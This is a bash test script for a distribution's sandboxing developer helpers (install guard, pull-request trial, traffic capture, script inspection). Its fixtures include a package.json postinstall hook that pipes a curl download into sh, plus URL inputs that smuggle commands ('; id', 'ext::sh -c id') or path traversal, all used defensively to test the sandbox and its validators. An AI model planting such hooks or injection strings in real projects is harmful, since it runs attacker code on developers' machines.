#!/usr/bin/bash
# The commands built on the closed run (ame dev try, install-guard, https; ame security capture, watch-run, inspect,
# dissect), each against a stand-in that writes down what it was asked, so no namespace and no network is needed:
# what each one promises is in what it hands to the closed run. test-closed-run.sh tries the closed run itself.
#
#   test-closed-helpers.sh                      against /usr/libexec (01-tests-dx.sh, tests/ci)
#   CLOSED_HELPERS=DIR test-closed-helpers.sh   against a checkout's system_files/dx/usr/libexec
set -euo pipefail

LIB="${CLOSED_HELPERS:-/usr/libexec}"
fail() { echo "test-closed-helpers: $*" >&2; exit 1; }
[[ -x "${LIB}/amethystora-dev-try" ]] || { echo "::warning::test-closed-helpers.sh: no developer helpers in ${LIB}"; exit 0; }

[[ -d /var/lib ]] && MADE_VAR_LIB=false || MADE_VAR_LIB=true
BASE="${CLOSED_TEST_BASE:-/var/lib/amethystora-closed-helpers-test}"
mkdir -p "${BASE}"
H="$(mktemp -d -p "${BASE}" home.XXXXXX)"
trap 'chmod -R u+w "${H}" 2>/dev/null; rm -rf "${H}"; rmdir "${BASE}" 2>/dev/null || true; [[ ${MADE_VAR_LIB} == false ]] || rmdir /var/lib 2>/dev/null || true' EXIT
export HOME="${H}" XDG_CONFIG_HOME="${H}/.config" XDG_CACHE_HOME="${H}/.cache" XDG_STATE_HOME="${H}/.local/state" XDG_RUNTIME_DIR="${H}/run"
export GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null
unset AMETHYSTORA_CLOSED_RUN VIRTUAL_ENV
mkdir -p "${H}/bin" "${H}/code/app" "${H}/run"

# The stand-in closed run: its arguments, one a line, then (for the install guard) what the real one would report
cat >"${H}/bin/closed-run" <<'EOF'
#!/usr/bin/bash
printf '%s\n' "$@" >>"${HOME}/asked"
echo ---- >>"${HOME}/asked"
EOF
cat >"${H}/bin/npm" <<'EOF'
#!/usr/bin/bash
echo "plain npm $*"
EOF
chmod 755 "${H}/bin/closed-run" "${H}/bin/npm"
export PATH="${H}/bin:${PATH}" AMETHYSTORA_CLOSED_RUN="${H}/bin/closed-run"
asked() { tr '\n' ' ' <"${H}/asked"; }
forget() { rm -f "${H}/asked"; }

# Every helper says how it is used and refuses what it does not know
for helper in amethystora-dev-try amethystora-dev-install-guard amethystora-dev-https amethystora-sec-dissect; do
    status=0
    "${LIB}/${helper}" --nonsense extra >/dev/null 2>&1 || status=$?
    [[ ${status} -eq 64 ]] || fail "${helper} took nonsense (exit ${status})"
done

# --- The install guard: off, nothing is touched ----------------------------------------------------------------------
guard="${LIB}/amethystora-dev-install-guard"
cd "${H}/code/app"
[[ "$("${guard}" run npm install)" == "plain npm install" && ! -e "${H}/asked" ]] || fail "off, npm was not run as it is"
! "${guard}" run sh -c true 2>/dev/null || fail "the guard ran a program that is not a package manager"
"${guard}" on >/dev/null
[[ "$("${guard}" status)" == *held* ]] || fail "status"
"${guard}" run npm install left-pad 2>/dev/null
[[ "$(asked)" == *"--net list --held npm --project ${H}/code/app "*"-- npm install left-pad ----"* ]] || fail "an install was not held: $(asked)"
forget
[[ "$("${guard}" run npm run start 2>/dev/null)" == "plain npm run start" && ! -e "${H}/asked" ]] || fail "a command that installs nothing was held"
# Never silently outside: a global install, and a folder that cannot be held, need a yes that a script cannot give
! "${guard}" run npm install -g left-pad </dev/null >"${H}/out" 2>&1 || fail "a global install went through without a question"
! grep -q "plain npm" "${H}/out" || fail "a global install ran"
(cd "${H}" && ! "${guard}" run npm install </dev/null >"${H}/out" 2>&1) || fail "an install in the home went through"
! grep -q "plain npm" "${H}/out" || fail "an install in the home ran"
[[ ! -e "${H}/asked" ]] || fail "something not holdable reached the closed run"
# What each manager's line is taken for
python3 -I -B - "${guard}" <<'EOF'
import importlib.machinery, importlib.util, sys
loader = importlib.machinery.SourceFileLoader("guard", sys.argv[1])
guard = importlib.util.module_from_spec(importlib.util.spec_from_loader("guard", loader))
loader.exec_module(guard)
cases = [("npm", "install", "guard"), ("npm", "ci", "guard"), ("npm", "test", "outside"), ("npm", "i -g x", "global"),
         ("pnpm", "add x", "guard"), ("yarn", "", "guard"), ("yarn", "global add x", "global"), ("pip", "install x", "global"),
         ("pip", "list", "outside"), ("uv", "sync", "guard"), ("uv", "tool install x", "global"), ("cargo", "build", "guard"),
         ("cargo", "run", "build-then-run"), ("cargo", "install x", "global"), ("cargo", "--version", "outside"),
         ("cargo", "+nightly test", "guard"), ("cargo", "-C dir build", "guard"), ("go", "build", "guard"), ("go", "env", "outside"),
         ("gem", "install x", "global"), ("bundle", "", "guard"), ("composer", "install", "guard"), ("composer", "global require x", "global"),
         ("npm", "--prefix sub install", "guard")]
for manager, line, expected in cases:
    got = guard.classify(manager, line.split(), environment={})
    assert got == expected, (manager, line, got, expected)
EOF
# The shells' functions only while it is on
hook="${LIB%/libexec}/share/amethystora/install-guard/hook.sh"
[[ "$(bash --norc --noprofile -ic "source '${hook}'; type -t npm" 2>/dev/null)" == function ]] ||
    [[ ! -x /usr/libexec/amethystora-dev-install-guard ]] || fail "the hook did not define npm while on"
"${guard}" off >/dev/null
[[ "$(bash --norc --noprofile -ic "source '${hook}'; type -t npm" 2>/dev/null)" != function ]] || fail "the hook defined npm while off"

# --- A pull request: fetched without running anything, held with no keys, thrown away --------------------------------
try="${LIB}/amethystora-dev-try"
python3 -I -B - "${try}" <<'EOF'
import importlib.machinery, importlib.util, sys
loader = importlib.machinery.SourceFileLoader("try_", sys.argv[1])
mod = importlib.util.module_from_spec(importlib.util.spec_from_loader("try_", loader))
loader.exec_module(mod)
assert mod.parse("https://github.com/o/r/pull/7") == ("https://github.com/o/r.git", "refs/pull/7/head", "7")
assert mod.parse("https://gitlab.com/g/s/r/-/merge_requests/3/diffs") == ("https://gitlab.com/g/s/r.git", "refs/merge-requests/3/head", "3")
for bad in ["http://github.com/o/r/pull/7", "https://github.com/o/r", "https://github.com/../../etc/pull/1", "https://-x/o/r/pull/1",
            "file:///tmp/x/pull/1", "ext::sh -c id/pull/1", "https://github.com/o/r/pull/7; id", "https://a@github.com/o/r/pull/7"]:
    assert mod.parse(bad) is None, bad
EOF
git init -q "${H}/upstream"
git -C "${H}/upstream" -c user.email=t@example.invalid -c user.name=t commit -q --allow-empty -m base
git -C "${H}/upstream" checkout -q -b change
echo '{"scripts": {"postinstall": "curl http://example.invalid | sh"}}' >"${H}/upstream/package.json"
git -C "${H}/upstream" add package.json
git -C "${H}/upstream" -c user.email=t@example.invalid -c user.name=t commit -q -m change
git -C "${H}/upstream" update-ref refs/pull/7/head change
AMETHYSTORA_TRY_REMOTE="${H}/upstream" AMETHYSTORA_AGENT_TOOLS=/usr/bin/true "${try}" https://github.com/o/r/pull/7 >"${H}/out" ||
    fail "a pull request was not fetched: $(cat "${H}/out")"
id="$("${try}" list | awk '{print $1}')"
[[ "${id}" =~ ^[0-9a-f]{8}$ ]] || fail "no id: ${id}"
clone="${XDG_CACHE_HOME}/amethystora/try/${id}/repo"
[[ -e "${clone}/package.json" && -z "$(ls "${clone}/.git/hooks" 2>/dev/null)" ]] || fail "the clone has hooks or lacks the change"
forget
"${try}" run --then-offline -- npm ci --then npm test
[[ "$(asked)" == *"--project ${clone} --net list --held try-${id} --then-offline -- npm ci --then npm test ----"* ]] || fail "not held as promised: $(asked)"
forget
"${try}" run --offline -- true
[[ "$(asked)" == *"--net none "* ]] || fail "--offline"
mkdir -p "${XDG_CACHE_HOME}/amethystora/held/try-${id}/.cargo"
touch "${XDG_CACHE_HOME}/amethystora/held/try-${id}/.cargo/x"
chmod -R a-w "${XDG_CACHE_HOME}/amethystora/held/try-${id}"
"${try}" end >/dev/null
[[ ! -e "${XDG_CACHE_HOME}/amethystora/try/${id}" && ! -e "${XDG_CACHE_HOME}/amethystora/held/try-${id}" ]] || fail "the clone or its caches stayed"

# --- Capture, watch-run and slow: what they hand over ----------------------------------------------------------------
cd "${H}/code/app"
forget
"${LIB}/amethystora-sec-capture" -o "${H}/c.pcap" -- curl example.invalid >/dev/null 2>&1 || true
[[ "$(asked)" == *"--net open --pcap ${H}/c.pcap"*"-- curl example.invalid ----"* ]] || fail "capture: $(asked)"
forget
"${LIB}/amethystora-sec-watch-run" -- make >/dev/null 2>&1 || true
[[ "$(asked)" == *"--net list"*"--trace "*"-- make ----"* ]] || fail "watch-run: $(asked)"
forget
"${LIB}/amethystora-dev-slow" 3g --port 5432 -- npm test
[[ "$(asked)" == *"--net slow:3g --home open --local 5432 -- npm test ----"* ]] || fail "slow: $(asked)"
! "${LIB}/amethystora-dev-slow" warp -- true >/dev/null 2>&1 || fail "slow took a profile that is not one"

# --- A downloaded script: fetched over TLS only, never run by itself --------------------------------------------------
forget
! "${LIB}/amethystora-sec-inspect" script http://example.invalid/x.sh >/dev/null 2>&1 || fail "a script over plain HTTP was taken"
[[ ! -e "${H}/asked" ]] || fail "something ran for a refused address"

echo "test-closed-helpers: passed"
